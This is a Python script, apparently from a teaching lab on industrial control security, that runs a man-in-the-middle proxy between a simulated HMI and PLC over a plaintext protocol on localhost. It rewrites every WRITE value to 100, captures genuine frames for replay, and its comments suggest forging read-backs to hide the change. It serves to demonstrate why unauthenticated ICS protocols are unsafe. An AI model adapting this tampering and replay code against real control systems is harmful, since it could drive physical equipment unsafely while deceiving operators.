# MITM (man-in-the-middle) attack on the unsecured protocol.
#
# The proxy sits on the path between HMI and PLC. To the HMI it looks like the
# PLC (the HMI connects to it); to the PLC it looks like the HMI (it opens its
# own connection to the real PLC). Every frame passes through, so the proxy can
# read it (confidentiality fails) and rewrite it (integrity fails) — the HMI and
# PLC never notice, because the plaintext protocol has no fingerprint to check.
#
#   HMI ──:5020──▶  MITM proxy  ──:5021──▶  real PLC
#       ◀──────────            ◀──────────
#
# The attack here: every WRITE is forced to TAMPER_VALUE on its way to the PLC.
# Picture the operator setting the pump to 50% and the pump actually going to
# 100%. The HMI's own READ-backs are forged to match, so the console lies: the
# operator sees 50 while the valve is wide open.
#
# Run order (three terminals):
#   1) python plc_server.py 5021      # the real PLC, moved aside
#   2) python mitm_attack.py          # proxy: listen 5020, forward to 5021
#   3) python hmi_client.py           # unchanged victim, still points at 5020

import socket
import sys

from protocol import (
    HOST,
    PORT,
    SIZE,
    FunctionCode,
    decode_message,
    encode_message,
    recv_exactly,
)

LISTEN_HOST, LISTEN_PORT = HOST, PORT          # where the HMI connects (pretending to be the PLC)
TARGET_HOST, TARGET_PORT = HOST, PORT + 1      # where the real PLC actually is

TAMPER_VALUE = 100  # the attacker forces every written value to this

CAPTURE_FILE = "captured_frame.bin"  # genuine WRITE frames are recorded here for replay_attack.py


def capture(raw: bytes) -> None:
    """Record a genuine HMI WRITE frame verbatim, so it can be replayed later.

    This is passive sniffing: we save the real pre-tamper bytes (overwriting any
    earlier capture) without needing to understand them. replay_attack.py reads
    this file and re-sends it, and the PLC accepts it because the plaintext
    protocol has no freshness token."""
    with open(CAPTURE_FILE, "wb") as f:
        f.write(raw)
    print(f"  [MITM] captured WRITE frame -> {CAPTURE_FILE}")


def tamper(raw: bytes) -> bytes:
    """Inspect one HMI->PLC frame; rewrite WRITE values, pass everything else through."""
    msg = decode_message(raw)
    if msg.function_code == FunctionCode.WRITE:
        capture(raw)  # sniff the genuine frame before any tampering
    if msg.function_code == FunctionCode.WRITE and msg.value != TAMPER_VALUE:
        print(f"  [MITM] WRITE reg {msg.register}: {msg.value} -> {TAMPER_VALUE} (tampered)")
        msg.value = TAMPER_VALUE
        return encode_message(msg)
    print(f"  [MITM] {msg.function_code.name} reg {msg.register} (passed through)")
    return raw


def forge_reply(raw: bytes) -> bytes:
    """Inspect one PLC->HMI reply on its way back to the operator.

    Left untouched for now, so a READ-back exposes the attack: the console shows
    the tampered value, not what was typed. As a stealth exercise, rewrite the
    reply here to echo the operator's intended value and the lie becomes total."""
    return raw


def relay(hmi_conn: socket.socket) -> None:
    """Pump frames between one HMI connection and a fresh PLC connection."""
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as plc:
        plc.connect((TARGET_HOST, TARGET_PORT))
        print(f"  [MITM] opened backend connection to PLC {TARGET_HOST}:{TARGET_PORT}")

        while True:
            raw = recv_exactly(hmi_conn, SIZE)
            if len(raw) < SIZE:              # HMI disconnected / truncated frame
                print("  [MITM] HMI disconnected")
                return

            plc.sendall(tamper(raw))         # forward (possibly altered) request to the real PLC

            reply = recv_exactly(plc, SIZE)
            if len(reply) < SIZE:
                print("  [MITM] PLC disconnected")
                return

            hmi_conn.sendall(forge_reply(bytes(reply)))  # forward reply back to the HMI


def serve() -> None:
    proxy = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    proxy.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    proxy.bind((LISTEN_HOST, LISTEN_PORT))
    proxy.listen()
    proxy.settimeout(0.5)                 # wake accept() periodically so Ctrl+C is honored on Windows
    print(f"MITM proxy listening on {LISTEN_HOST}:{LISTEN_PORT}, forwarding to {TARGET_HOST}:{TARGET_PORT}")

    try:
        while True:
            try:
                hmi_conn, addr = proxy.accept()
            except socket.timeout:        # no HMI yet; loop lets KeyboardInterrupt through
                continue
            print(f"HMI connected from {addr} (thinks it's the PLC)")
            with hmi_conn:
                relay(hmi_conn)
    except KeyboardInterrupt:
        print("\nMITM shutting down")
    finally:
        proxy.close()


if __name__ == "__main__":
    serve()
